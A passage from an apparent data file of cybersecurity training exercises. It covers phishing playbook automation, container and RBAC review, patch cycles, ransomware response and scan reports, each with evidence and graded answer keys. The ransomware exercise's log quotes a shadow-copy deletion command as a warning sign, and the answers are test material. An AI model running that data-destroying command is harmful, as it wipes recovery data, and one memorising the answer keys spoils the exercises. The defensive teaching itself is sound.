          "Item | Figure\nReported emails per month | 400\nAnalyst time per report today (timed by Tom) | about 15 minutes\nTime per report with enrichment done automatically (estimate) | about 3 minutes\nMean time from report to closure today | 6 hours",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Which steps are the best candidates to automate first?",
        options: [
          { id: "a", label: "Repetitive, rule-based, low-risk steps such as pulling out the sender and URLs and looking up reputation" },
          { id: "b", label: "The decision to disable an executive's account, because it is the most important" },
          { id: "c", label: "Everything at once, before the manual process is written down" },
          { id: "d", label: "Taking a production server offline whenever an alert fires" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: automate the same first steps every time, which are rule-based and low risk. Judgement-heavy steps depend on business context, and you need a process that already works by hand before automating it.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 2,
        prompt: "Put the playbook steps in order, from the trigger to the end.",
        items: [
          { id: "remove", label: "Remove the message and block the sender, after approval" },
          { id: "search", label: "Search other mailboxes for the same message" },
          { id: "lookup", label: "Look up the URLs, domains and file hashes" },
          { id: "extract", label: "Extract the sender, URLs and attachments" },
          { id: "reply", label: "Reply to the reporter and close the case" },
          { id: "approve", label: "If it looks malicious, ask an analyst to approve removal" },
        ],
        answer: ["extract", "lookup", "search", "approve", "remove", "reply"],
        explanation:
          "Lesson 2: a playbook is a defined sequence that a trigger (here, an email to the phishing mailbox) starts. The read-only steps come first, the approval step pauses until a person decides, and the change comes only after it.",
      },
      {
        id: "levels",
        kind: "table",
        lesson: 4,
        prompt: "For each action, choose how much automation it should have.",
        columns: ["Action", "Level"],
        rows: [
          { id: "note", label: "Adding the reputation results to the case", cells: [{ id: "note", column: "Level" }] },
          { id: "quarantine", label: "Removing the message from all mailboxes and blocking the sender", cells: [{ id: "quarantine", column: "Level" }] },
          { id: "exec", label: "Disabling the account of a senior executive who clicked the link", cells: [{ id: "exec", column: "Level" }] },
        ],
        options: [
          { id: "auto", label: "Fully automatic" },
          { id: "approve", label: "Human approves first" },
          { id: "manual", label: "Manual decision by a person" },
        ],
        answer: { note: "auto", quarantine: "approve", exec: "manual" },
        explanation:
          "Lesson 4: match the level of automation to the confidence of the signal and the impact of the action. Adding a note is low impact, removing mail changes something so a person approves, and an executive's account depends on business context.",
      },
      {
        id: "enrich",
        kind: "single",
        lesson: 3,
        prompt: "The reputation lookup for a link returns \"no known bad\". What should the playbook do with that?",
        options: [
          { id: "a", label: "Record it as evidence in the case; a clean result means not known to be bad, not safe, because new attacker infrastructure has no history" },
          { id: "b", label: "Treat it as proof the email is safe and close the case" },
          { id: "c", label: "Treat it as proof the email is malicious" },
          { id: "d", label: "Upload the reporter's whole mailbox to the lookup site to be sure" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a reputation result is evidence, not a verdict. Enrichment is read-only and safe to automate, but it can leak data to a public service, and lookups can fail, so the playbook should note a failed lookup and carry on.",
      },
      {
        id: "guardrails",
        kind: "multi",
        lesson: 4,
        prompt: "Which guardrails should the blocking part of the playbook have?",
        options: [
          { id: "limit", label: "A limit on how many mailboxes or senders it can change in an hour" },
          { id: "allow", label: "An allow-list of senders and domains it must never block without a person, such as partners and executives" },
          { id: "kill", label: "A kill switch to turn the playbook off quickly" },
          { id: "undo", label: "An undo step, so a removed message can be restored" },
          { id: "delete", label: "Permanent deletion of messages, to save storage" },
          { id: "trust", label: "Trusting the sender field in the email as always correct" },
        ],
        answer: ["limit", "allow", "kill", "undo"],
        explanation:
          "Lesson 4: use limits, allow-lists, a kill switch and reversible actions with a tested rollback. Deleting cannot be undone, and playbook input is untrusted: an attacker who can make a detection fire on purpose could use a blocking playbook to cause an outage.",
      },
      {
        id: "partner",
        kind: "single",
        lesson: 4,
        prompt: "An attacker sends phishing from a look-alike of a partner's domain. What does this show about the design?",
        options: [
          { id: "a", label: "Playbook input is untrusted: a weak signal must not automatically block a partner's domain, so blocking needs approval and an allow-list check" },
          { id: "b", label: "Nothing; the playbook should block every domain it sees at once" },
          { id: "c", label: "The approval step should be removed to respond faster" },
          { id: "d", label: "The playbook should reply to the sender to ask whether it is real" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: automation expands what an attacker can abuse. Keep a person in the loop for actions that change something, prefer reversible actions and keep a record of who approved what.",
      },
      {
        id: "metrics",
        kind: "multi",
        lesson: 5,
        prompt: "Tom needs to show the playbook works. Which measures should the plan include?",
        options: [
          { id: "median", label: "Median and mean time from report to closure, measured before and after, with the start and end points written down" },
          { id: "saved", label: "Time saved: runs per month multiplied by minutes saved per run, using the timed manual process" },
          { id: "reversed", label: "How often analysts reverse or correct the playbook's decision, and the false positives it caused" },
          { id: "runs", label: "The number of times the playbook ran, on its own" },
          { id: "feel", label: "Analysts' guess at how much faster it feels" },
        ],
        answer: ["median", "saved", "reversed"],
        explanation:
          "Lesson 5: choose metrics before automating so you can compare, report the median as well as the mean, estimate time saved from timed figures, and measure quality too. \"It ran 10,000 times\" is a vanity metric that says nothing about whether it helped.",
      },
      {
        id: "saved",
        kind: "single",
        lesson: 5,
        prompt: "Using Tom's figures (400 reports a month, about 15 minutes by hand, about 3 minutes with enrichment automated), how much analyst time does the playbook save each month?",
        options: [
          { id: "a", label: "About 80 hours (400 x 12 minutes = 4,800 minutes)" },
          { id: "b", label: "About 100 hours (400 x 15 minutes)" },
          { id: "c", label: "About 20 hours (400 x 3 minutes)" },
          { id: "d", label: "About 12 hours (400 x 12 minutes / 400)" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: time saved is runs per month multiplied by minutes saved per run. 15 minus 3 is 12 minutes saved, and 400 x 12 = 4,800 minutes, which is 80 hours. The 3 minutes is an estimate, so it should be measured after launch.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "container-and-kubernetes-security",
    slug: "review-a-container-deployment",
    ticket: {
      id: "REQ-4053",
      title: "Review a Container Deployment",
      priority: "Normal",
      from: "Tomas Novak, Web Team Lead",
      request:
        "The team pulls public images and runs them as root. Review the setup and recommend safer practice.",
      requirements: [
        "Use the evidence on this page: Tomas's note, the pod specification, the image scan summary and the RBAC listing.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Tomas's note",
        kind: "email",
        body:
          "Subject: Containers - is this OK?\n\nHi,\nWe moved the web app into containers last month and it has been great. We pull the base image from a public registry, run it as root because that was the only way the file uploads worked, and we mounted the Docker socket into the build container so it can build images. Someone said containers are as safe as virtual machines so I did not worry. Could you review what we have and tell us what to change before the audit?\nThanks, Tomas",
      },
      {
        id: "pod",
        title: "Pod specification (web namespace)",
        kind: "log",
        body:
          "image: publicrepo.example/webapp:latest\nsecurityContext:\n  runAsUser: 0\n  privileged: true\nvolumes:\n  - /var/run/docker.sock mounted into build pod\nreadOnlyRootFilesystem: not set\nresources.limits: not set\nserviceAccountName: default (token auto-mounted)\nNetworkPolicy objects in namespace: none",
      },
      {
        id: "scan",
        title: "Image scan summary (webapp:latest)",
        kind: "table",
        body:
          "Finding | Severity | Fix available\nOpenSSL library CVE in base layer | Critical | Yes, newer base image\nOld package in unused tools layer | Medium | Yes\nAPI key found in a Dockerfile layer | High | Remove and rotate\nScan last run | 5 months ago | -",
      },
      {
        id: "rbac",
        title: "Who can do what (RBAC listing)",
        kind: "table",
        body:
          "Binding | Subject | Role | Notes\nweb-admin | service account web-app | cluster-admin | Created to fix a permission error, nobody remembers why\nmonitor-read | service account monitor | view (namespace web) | Reads pod status only\nci-deploy | service account ci | edit (namespace web) | Used by the pipeline\ncontractor-all | user ext-dev | verbs * on resources * | Contractor left in October",
      },
    ],
    parts: [
      {
        id: "isolation",
        kind: "single",
        lesson: 1,
        prompt: "Tomas says containers are as safe as virtual machines. What is the accurate correction?",
        options: [
          { id: "a", label: "A container is an ordinary process with a restricted view of the host and it shares the host kernel, so it is not a security boundary on its own." },
          { id: "b", label: "Containers have their own kernel, but a weaker one than a virtual machine." },
          { id: "c", label: "Containers are equally isolated as long as they are started from an official image." },
          { id: "d", label: "Containers are not isolated at all; they only share files." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: namespaces limit what a process can see and cgroups limit what it can use, but containers share the host's kernel. A kernel flaw or excess privilege can let a process escape, so patching and least privilege still matter.",
      },
      {
        id: "spec",
        kind: "multi",
        lesson: 3,
        prompt: "Which settings in the pod specification are risks to fix? Choose all that apply.",
        options: [
          { id: "root", label: "The process runs as user 0 (root)" },
          { id: "priv", label: "The container runs in privileged mode" },
          { id: "socket", label: "The Docker socket is mounted into the build pod" },
          { id: "limits", label: "No CPU or memory limits are set" },
          { id: "rofs", label: "The root filesystem is not read-only" },
          { id: "ns", label: "The pod is in a namespace called web" },
        ],
        answer: ["root", "priv", "socket", "limits", "rofs"],
        explanation:
          "Lesson 3: do not run as root, never use privileged mode for ordinary applications, do not mount the runtime socket (access to it is effectively control of the host), set resource limits and use a read-only root filesystem. A namespace name is not a risk.",
      },
      {
        id: "image",
        kind: "table",
        lesson: 2,
        prompt: "Decide what to do about each item from the image review.",
        columns: ["Item", "Action"],
        rows: [
          { id: "tag", label: "The image is referenced as :latest", cells: [{ id: "tag", column: "Action" }] },
          { id: "crit", label: "Critical OpenSSL finding with a fix in a newer base image", cells: [{ id: "crit", column: "Action" }] },
          { id: "key", label: "An API key is stored in a Dockerfile layer", cells: [{ id: "key", column: "Action" }] },
          { id: "old", label: "The scan last ran five months ago", cells: [{ id: "old", column: "Action" }] },
        ],
        options: [
          { id: "pin", label: "Pin the image by digest" },
          { id: "rebuild", label: "Rebuild on a patched, minimal base image" },
          { id: "rotate", label: "Remove it from the image and rotate the key" },
          { id: "rescan", label: "Scan in the pipeline and rescan stored images regularly" },
          { id: "ignore", label: "Accept the risk because it is an internal app" },
        ],
        answer: { tag: "pin", crit: "rebuild", key: "rotate", old: "rescan" },
        explanation:
          "Lesson 2: a tag such as latest can change under you, so pin by digest. A critical, fixable finding is fixed by rebuilding from a patched, minimal base. Anyone who can pull the image can read a secret from its layers, so remove it and rotate it. New CVEs appear after a build, so scan in the pipeline and rescan stored images.",
      },
      {
        id: "upload",
        kind: "single",
        lesson: 3,
        prompt: "The app only runs as root \"so file uploads work\". What is the right way to handle this?",
        options: [
          { id: "a", label: "Run as a non-root user, find the exact path the app writes to and mount only that as writable, and drop all capabilities." },
          { id: "b", label: "Keep root but add a read-only root filesystem." },
          { id: "c", label: "Keep privileged mode; it is safer than root without it." },
          { id: "d", label: "Disable resource limits so uploads have enough memory." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: set a non-root user, drop all capabilities and add back only what is proven necessary, and mount only the writable paths the application needs. Granting privileges to fix a permissions error is a listed common mistake; find the missing permission instead.",
      },
      {
        id: "rbac",
        kind: "multi",
        lesson: 4,
        prompt: "Using the RBAC listing, which bindings should be removed or reduced? Choose all that apply.",
        options: [
          { id: "webadmin", label: "web-admin: cluster-admin for the web-app service account" },
          { id: "contractor", label: "contractor-all: wildcard access for a user who has left" },
          { id: "monitor", label: "monitor-read: view in the web namespace" },
          { id: "ci", label: "ci-deploy: edit in the web namespace" },
        ],
        answer: ["webadmin", "contractor"],
        explanation:
          "Lesson 4: avoid cluster-admin for applications and avoid wildcards, and remove any binding without a clear owner and reason. A read-only view role and a namespace-scoped pipeline role are least-privilege patterns, though the pipeline's edit role should still be reviewed.",
      },
      {
        id: "netsecret",
        kind: "multi",
        lesson: 4,
        prompt: "The namespace has no NetworkPolicy and the pod uses the default service account with its token mounted. Which changes follow the lesson? Choose all that apply.",
        options: [
          { id: "deny", label: "Add a default-deny ingress policy, then allow only the flows the app needs" },
          { id: "plugin", label: "Confirm the cluster's network plugin enforces NetworkPolicy" },
          { id: "sa", label: "Use a dedicated service account and set automountServiceAccountToken to false if the app does not call the API" },
          { id: "b64", label: "Leave secrets as they are because base64 protects them" },
          { id: "enc", label: "Enable encryption at rest for secrets and limit who can read them with RBAC" },
        ],
        answer: ["deny", "plugin", "sa", "enc"],
        explanation:
          "Lesson 4: by default every pod can reach every other pod, so use default deny and check the plugin enforces it. Give each application its own service account and do not mount a token it does not need. Base64 is encoding, not encryption, so enable encryption at rest and restrict who can read secrets.",
      },
      {
        id: "runtime",
        kind: "order",
        lesson: 5,
        prompt: "A runtime alert shows a shell started inside a web pod. Put the first three response steps in order.",
        items: [
          { id: "replace", label: "Replace the pod from a clean, trusted image rather than cleaning it in place" },
          { id: "isolate", label: "Isolate the pod, for example with a restrictive network policy" },
          { id: "evidence", label: "Preserve evidence: logs and the image digest" },
        ],
        answer: ["isolate", "evidence", "replace"],
        explanation:
          "Lesson 5: isolate the pod, preserve evidence such as logs and the image digest, then replace the pod from a clean image rather than cleaning it by hand.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "vulnerability-management-lifecycle",
    slug: "set-up-a-patch-cycle",
    ticket: {
      id: "CHG-4039",
      title: "Set Up a Patch Cycle",
      priority: "Normal",
      from: "Ines Duarte, Infrastructure Manager",
      request:
        "Patching happens whenever someone remembers. Define a cycle with owners, deadlines and what we measure.",
      requirements: [
        "Use the evidence on this page: Ines's note, the asset list and the deadline table.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ines's note",
        kind: "email",
        body:
          "Subject: Patching\n\nHi,\nServers are patched when someone remembers, and nobody can tell me which ones are behind. We keep a spreadsheet of servers that was last updated a long time ago. I want a procedure we can put in policy: the stages, who owns each, deadlines by severity, how we handle things we cannot patch, and a monthly report.\nInes",
      },
      {
        id: "assets",
        title: "What we know about our systems",
        kind: "table",
        body:
          "Asset | Address | Owner | Notes\nweb01 | 192.0.2.10 | Web team | Internet-facing, holds customer orders\nfile01 | 192.0.2.20 | Infrastructure | Internal file server\nold-scan01 | 192.0.2.60 | Lab team | Lab instrument PC, vendor software only runs on an end-of-life operating system\nUnknown laptop | seen on Wi-Fi | Nobody | Not in the spreadsheet",
      },
      {
        id: "findings",
        title: "This month's scanner findings",
        kind: "table",
        body:
          "Finding | Asset | CVSS | On the known-exploited list? | Exposed to internet?\nF1 | web01 | 7.5 (High) | Yes | Yes\nF2 | file01 | 9.8 (Critical) | No | No, internal only\nF3 | file01 | 5.3 (Medium) | No | No\nF4 | old-scan01 | 8.8 (High) | No | No, isolated VLAN",
      },
    ],
    parts: [
      {
        id: "cycle",
        kind: "order",
        lesson: 3,
        prompt: "Put the stages of the vulnerability management cycle in order.",
        items: [
          { id: "verify", label: "Verify: rescan or recheck that the fix worked" },
          { id: "prioritise", label: "Prioritise: decide what to fix first" },
          { id: "remediate", label: "Remediate: patch, mitigate, isolate or formally accept" },
          { id: "discover", label: "Discover: find assets and their vulnerabilities" },
        ],
        answer: ["discover", "prioritise", "remediate", "verify"],
        explanation:
          "Lesson 3: the cycle is discover, prioritise, remediate and verify, and it repeats because new flaws are published every day.",
      },
      {
        id: "inventory",
        kind: "multi",
        lesson: 2,
        prompt: "How should the team build a trustworthy asset list? Pick every source worth using.",
        options: [
          { id: "scan", label: "Discovery scans of address ranges the team is authorised to scan" },
          { id: "dir", label: "The directory and endpoint management tools" },
          { id: "cloud", label: "Cloud provider APIs" },
          { id: "buy", label: "Network access logs and purchasing records" },
          { id: "sheet", label: "The old spreadsheet on its own, because it is the official list" },
          { id: "any", label: "Scan every network you can reach, with or without permission" },
        ],
        answer: ["scan", "dir", "cloud", "buy"],
        explanation:
          "Lesson 2: no single source is complete, so combine several, and refresh them because an inventory goes stale. Scanning needs a written scope agreed with owners. Unknown assets such as the laptop on Wi-Fi are never patched until they are found.",
      },
      {
        id: "record",
        kind: "table",
        lesson: 2,
        prompt: "For each asset, pick what is missing or needed for a useful inventory record.",
        columns: ["Asset", "Needed"],
        rows: [
          { id: "laptop", label: "Unknown laptop seen on Wi-Fi", cells: [{ id: "laptop", column: "Needed" }] },
          { id: "web01", label: "web01, internet-facing and holding customer orders", cells: [{ id: "web01", column: "Needed" }] },
        ],
        options: [
          { id: "owner", label: "Find it and give it a named owner who can approve changes" },
          { id: "crit", label: "Record it as high criticality and exposed to the internet" },
          { id: "ignore", label: "Leave it out until it causes a problem" },
        ],
        answer: { laptop: "owner", web01: "crit" },
        explanation:
          "Lesson 2: an asset record needs an owner, a criticality and whether it is exposed. Shadow IT is found, not ignored, and criticality ranks the work because the same flaw matters more on a public server holding customer data.",
      },
      {
        id: "first",
        kind: "single",
        lesson: 3,
        prompt: "Which finding should be worked on first?",
        options: [
          { id: "a", label: "F1: High, known to be exploited and on an internet-facing server" },
          { id: "b", label: "F2: the highest score, 9.8, so score alone decides" },
          { id: "c", label: "F3: the easiest to fix" },
          { id: "d", label: "F4: the oldest system" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: severity alone is not enough. A flaw that is known to be exploited on an internet-facing system goes first; lesson 4 gives it the shortest deadline and the emergency process.",
      },
      {
        id: "deadlines",
        kind: "table",
        lesson: 4,
        prompt: "Set the target to remediate for each condition in the draft policy (the example figures from the lesson).",
        columns: ["Severity or condition", "Target"],
        rows: [
          { id: "kev", label: "Known exploited, internet-facing", cells: [{ id: "kev", column: "Target" }] },
          { id: "critical", label: "Critical", cells: [{ id: "critical", column: "Target" }] },
          { id: "high", label: "High", cells: [{ id: "high", column: "Target" }] },
          { id: "medium", label: "Medium", cells: [{ id: "medium", column: "Target" }] },
          { id: "low", label: "Low", cells: [{ id: "low", column: "Target" }] },
        ],
        options: [
          { id: "days", label: "Within days (emergency process)" },
          { id: "d14", label: "Within 14 days" },
          { id: "d30", label: "Within 30 days" },
          { id: "d60", label: "Within 60 days" },
          { id: "window", label: "Next scheduled maintenance, or accept" },
        ],
        answer: { kev: "days", critical: "d14", high: "d30", medium: "d60", low: "window" },
        explanation:
          "Lesson 4: deadlines by severity make the process predictable. These figures are the lesson's example only; each organisation sets its own with the business and writes them in policy. Deadlines teams cannot meet are ignored.",
      },
      {
        id: "rollout",
        kind: "order",
        lesson: 4,
        prompt: "Put a safe monthly patch rollout in order.",
        items: [
          { id: "rings", label: "Roll out in rings during the agreed maintenance window" },
          { id: "verify", label: "Rescan to confirm the vulnerability is gone, then record it on the ticket" },
          { id: "pilot", label: "Apply the update to a pilot group or a matching test environment and watch for problems" },
          { id: "rollback", label: "Agree a rollback plan: a snapshot or backup, and a named person to decide" },
        ],
        answer: ["rollback", "pilot", "rings", "verify"],
        explanation:
          "Lesson 4: plan the rollback first, test on a pilot, then deploy in waves inside a maintenance window the business has agreed. Lesson 3 adds verification, because a patch that failed to install is still a vulnerability.",
      },
      {
        id: "restart",
        kind: "single",
        lesson: 4,
        prompt: "A ticket says \"installed, restart pending\". What status is it?",
        options: [
          { id: "a", label: "Not done yet: the system is still vulnerable until it restarts and a rescan confirms the fix" },
          { id: "b", label: "Done, because the update was installed" },
          { id: "c", label: "An accepted exception" },
          { id: "d", label: "A false positive" },
        ],
        answer: "a",
        explanation:
          "Lesson 4 lists treating \"installed, restart pending\" as done as a common mistake, and lesson 3 requires verification by rescan before closing.",
      },
      {
        id: "exception",
        kind: "multi",
        lesson: 5,
        prompt: "old-scan01 cannot be patched. What must the exception record contain?",
        options: [
          { id: "asset", label: "The asset and finding, and the reason it cannot be patched" },
          { id: "controls", label: "The compensating controls, such as an isolated VLAN, limited access and monitoring" },
          { id: "owner", label: "The risk owner who approved it, someone with authority over the business impact" },
          { id: "expiry", label: "An expiry date when it must be reviewed" },
          { id: "none", label: "Nothing more: an exception means the finding no longer counts" },
          { id: "never", label: "A promise it will never be reviewed" },
        ],
        answer: ["asset", "controls", "owner", "expiry"],
        explanation:
          "Lesson 5: an exception is a formal decision, not a way to ignore a finding. Without an expiry it becomes permanent without anyone deciding so, and legacy devices are isolated and monitored instead of patched.",
      },
      {
        id: "metrics",
        kind: "single",
        lesson: 5,
        prompt: "Next month the scanner covers twice as many assets and the open vulnerability count goes up. What should the report say?",
        options: [
          { id: "a", label: "Pair the count with coverage: more open findings after scanning more is expected, and the median and oldest time to remediate show the real trend" },
          { id: "b", label: "Report the count alone and say security got worse" },
          { id: "c", label: "Scan less so the count looks better" },
          { id: "d", label: "Report only the average and hide the oldest findings" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: a count alone misleads because it rises when you scan more of the network, which is good news. Report coverage, time to remediate by severity, overdue findings by owner and open exceptions, and show the oldest items separately.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "responding-to-ransomware",
    slug: "run-a-ransomware-response",
    ticket: {
      id: "INC-4059",
      title: "Run a Ransomware Response",
      priority: "Critical",
      from: "Priya Nair, Chief Operating Officer",
      request:
        "Files on the shared drive are being encrypted right now. Walk us through the response step by step.",
      requirements: [
        "Use the evidence on this page: the help desk message, the file server log excerpt and the recovery notes.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "report",
        title: "Help desk message",
        kind: "email",
        body:
          "Subject: URGENT: files will not open\n\nPriya,\nThree people in Finance cannot open spreadsheets on the S: drive. Their files now end in .locked and every folder has a file called README_RESTORE.txt. Finance say it started about ten minutes ago and more folders are changing as we speak. The file server is FS01 (192.0.2.20). The backup server is BK01 (192.0.2.30).\nSam, Service Desk",
      },
      {
        id: "log",
        title: "FS01 and EDR excerpt (times are UTC)",
        kind: "log",
        body:
          "09:02 EDR alert FS01: 4,100 files renamed in 3 minutes, new extension .locked\n09:02 FS01 process creation (4688): user svc-scan, cmd.exe /c vssadmin delete shadows /all /quiet\n09:03 FS01 SMB session: ws-fin-07 (192.0.2.57), user a.khan, writing to \\\\FS01\\Finance\n09:04 SIEM: EDR tamper alert on ws-fin-07, protection service stopped\n09:05 VPN log: svc-scan signed in from 198.51.100.44 (not a company address) at 07:40\n09:06 BK01: new admin sign-in from FS01 using svc-scan",
      },
      {
        id: "recovery",
        title: "Recovery notes from IT",
        kind: "table",
        body:
          "Item | Detail\nBackups on BK01 | Nightly, kept 30 days, on the same network as FS01\nOffline copy | Weekly tape, last taken Friday 04 December, stored offsite\nLast test restore | Never\nDomain controllers | DC01 and DC02; both reachable from FS01\nInvestigation so far | svc-scan first signed in from an unknown address on Thursday 03 December",
      },
    ],
    parts: [
      {
        id: "signs",
        kind: "multi",
        lesson: 1,
        prompt: "Which items in the evidence are signs of ransomware activity? Choose all that apply.",
        options: [
          { id: "rename", label: "Thousands of files renamed to a new extension in minutes" },
          { id: "shadow", label: "A shadow copy deletion command run by a service account" },
          { id: "tamper", label: "The EDR protection service stopped on ws-fin-07" },
          { id: "note", label: "A note file left in every folder" },
          { id: "vpn", label: "Users sometimes sign in over the VPN" },
          { id: "mail", label: "The help desk sent an email to the COO" },
        ],
        answer: ["rename", "shadow", "tamper", "note"],
        explanation:
          "Lesson 1: mass renames, ransom notes, shadow copy deletion (T1490) and security tool tampering (T1562) are the classic signs. Ordinary VPN use and a help desk email are not. The sign-in from an unknown address is worth following, but it is not by itself ransomware activity.",
      },
      {
        id: "question",
        kind: "single",
        lesson: 1,
        prompt: "The second line shows `vssadmin delete shadows /all /quiet` run by svc-scan. How should the analyst treat it?",
        options: [
          { id: "a", label: "A strong early signal: act now, because no legitimate scanning task needs to delete every shadow copy quietly" },
          { id: "b", label: "Routine housekeeping by a scanning account; wait for more evidence" },
          { id: "c", label: "Proof the file server needs a reboot" },
          { id: "d", label: "Something to investigate next week" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: shadow copy deletion by an unexpected account is rarely legitimate and removes the easiest way to restore files. Encryption can cross a share in minutes, so a responder acts on strong evidence without waiting for certainty.",
      },
      {
        id: "contain",
        kind: "order",
        lesson: 2,
        prompt: "Put the containment actions in the order a first responder should do them.",
        items: [
          { id: "backup", label: "Isolate BK01 and management access to the domain controllers so they are not hit next" },
          { id: "log", label: "Write down each action with the time, who did it and why" },
          { id: "isolate", label: "Use EDR network containment on FS01 and ws-fin-07 to stop the spread, leaving them powered on" },
          { id: "accounts", label: "Disable svc-scan and a.khan and close their sessions and VPN access" },
          { id: "channel", label: "Move the response team to a phone call or another channel the attacker cannot see" },
        ],
        answer: ["isolate", "accounts", "backup", "channel", "log"],
        explanation:
          "Lesson 2: stop the encryption first, isolating rather than powering off to keep memory evidence. Cut the attacker's access by disabling the accounts, protect what is not yet hit, use an out-of-band channel, and keep the action log that becomes the review timeline.",
      },
      {
        id: "poweroff",
        kind: "single",
        lesson: 2,
        prompt: "A manager says: \"Pull the plug on every machine in Finance right now.\" What is the better response?",
        options: [
          { id: "a", label: "Isolate the affected machines from the network and keep them running; power one down only if it cannot be isolated" },
          { id: "b", label: "Agree: switching off is always best because it destroys the malware" },
          { id: "c", label: "Reconnect them one by one to see which are encrypted" },
          { id: "d", label: "Reboot them so the encryption restarts cleanly" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a powered-off machine loses memory contents that can hold evidence, and shutting many down at once makes it hard to tell what was affected. CISA's guidance is to power down only a device you cannot disconnect from the network.",
      },
      {
        id: "tell",
        kind: "table",
        lesson: 3,
        prompt: "Decide who owns each decision. Pick the person or group for each item.",
        columns: ["Decision", "Owner"],
        rows: [
          { id: "regulator", label: "Whether and when to notify a regulator", cells: [{ id: "regulator", column: "Owner" }] },
          { id: "shutdown", label: "Isolating a host while files are still being encrypted", cells: [{ id: "shutdown", column: "Owner" }] },
          { id: "ransom", label: "Whether to consider paying a ransom", cells: [{ id: "ransom", column: "Owner" }] },
          { id: "facts", label: "Updating the facts sheet every 30 to 60 minutes", cells: [{ id: "facts", column: "Owner" }] },
        ],
        options: [
          { id: "mgmt", label: "Management and legal advisers, with law enforcement guidance" },
          { id: "responder", label: "The responder, as the runbook already allows" },
          { id: "commander", label: "The incident commander's team" },
          { id: "staff", label: "Any staff member who feels like it" },
        ],
        answer: { regulator: "mgmt", shutdown: "responder", ransom: "mgmt", facts: "commander" },
        explanation:
          "Lesson 3: regulator, law enforcement and ransom decisions belong to management and legal advisers, not the analyst. Isolation of an actively encrypting host should already be pre-authorised in the runbook, and the incident commander keeps the facts sheet current.",
      },
      {
        id: "statement",
        kind: "single",
        lesson: 3,
        prompt: "Priya wants to tell staff something now. Which holding statement is best?",
        options: [
          { id: "a", label: "\"We are dealing with an IT incident. Do not switch devices back on. Use the phone for urgent matters. Next update at 10:30.\"" },
          { id: "b", label: "\"No data has been stolen and everything will be fixed by lunchtime.\"" },
          { id: "c", label: "\"Ransomware has hit us; forward the details to your friends in other companies.\"" },
          { id: "d", label: "\"Send updates on the company email as usual.\"" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: say what is known, what is not yet known and when the next update comes. Never claim no data was taken before the facts are known, and do not coordinate over email the attacker may be watching.",
      },
      {
        id: "restore",
        kind: "multi",
        lesson: 4,
        prompt: "Before restoring from backups, which checks does the recovery plan need? Choose all that apply.",
        options: [
          { id: "eradicate", label: "Confirm the attacker has no access: reset credentials, remove persistence and close the entry point" },
          { id: "point", label: "Choose a restore point from before svc-scan first signed in from the unknown address" },
          { id: "integrity", label: "Check the backups are intact, for example with a test restore of a sample" },
          { id: "isolated", label: "Restore into an isolated network and scan the restored data before reconnecting" },
          { id: "nightly", label: "Restore last night's backup straight away because it is the newest" },
          { id: "dc", label: "Skip identity systems and restore file shares first" },
        ],
        answer: ["eradicate", "point", "integrity", "isolated"],
        explanation:
          "Lesson 4: restoring before eradication gets you encrypted again. The attacker was present from 03 December, so last night's backup may hold their tools. BK01 sits on the same network as FS01, so test the backups, and restore identity first, in an isolated network.",
      },
      {
        id: "review",
        kind: "single",
        lesson: 5,
        prompt: "Files are back and Priya wants to close the ticket. What should the analyst recommend?",
        options: [
          { id: "a", label: "Hold a blameless review with a timeline from the action log, find the root cause (an account used from an unknown address) and give each fix an owner and date" },
          { id: "b", label: "Close it: the files are back, so the incident is over" },
          { id: "c", label: "Blame the Finance staff who reported late" },
          { id: "d", label: "Reformat ws-fin-07 and consider the cause fixed" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: closing when systems return skips the review. Fix the entry point as well as the symptom, make actions owned and dated, and add detections for mass renames and shadow copy deletion. A blameless review finds process gaps instead of hiding them.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "vulnerability-scanning",
    slug: "run-and-read-a-scan-report",
    ticket: {
      id: "REQ-4040",
      title: "Run and Read a Scan Report",
      priority: "Normal",
      from: "Ines Duarte, Infrastructure Manager, Northwind Dental Group",
      request:
        "The scan of the server subnet finished. Make sense of the report and tell each owner what matters.",
      requirements: [
        "Use the evidence on this page: the approved scope, the scan run record, the report summary and the findings.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "scope",
        title: "Approved scope record",
        kind: "note",
        body:
          "Scan name:   Server subnet, monthly\nTargets:     192.0.2.0/24 (servers)\nExcluded:    192.0.2.250 (building controller, fragile)\nWindow:      Saturday 01:00-05:00\nPolicy:      Credentialed, safe checks on\nApproved by: Ines Duarte (Infrastructure Manager)\nContact:     security on-call, ext. 5500",
      },
      {
        id: "run",
        title: "Scan run record",
        kind: "log",
        body:
          "Started:       Tuesday 10:30\nTargets:       192.0.2.0/24, 198.51.100.0/24\nExclusions:    none\nPolicy:        Credentialed, safe checks off\nPlugin feed:   last updated 41 days ago\nHosts scanned: 31 of 31 responding hosts",
      },
      {
        id: "summary",
        title: "Report by host: unauthenticated and authenticated results",
        kind: "table",
        body:
          "Host          Role              Unauth    Auth      Credential status\n192.0.2.10    File server       4         37        OK\n192.0.2.11    Finance database  4         5         Login failed\n192.0.2.12    Linux web server  6         6         OK\n192.0.2.15    Domain member     3         29        OK",
      },
      {
        id: "findings",
        title: "Selected findings",
        kind: "table",
        body:
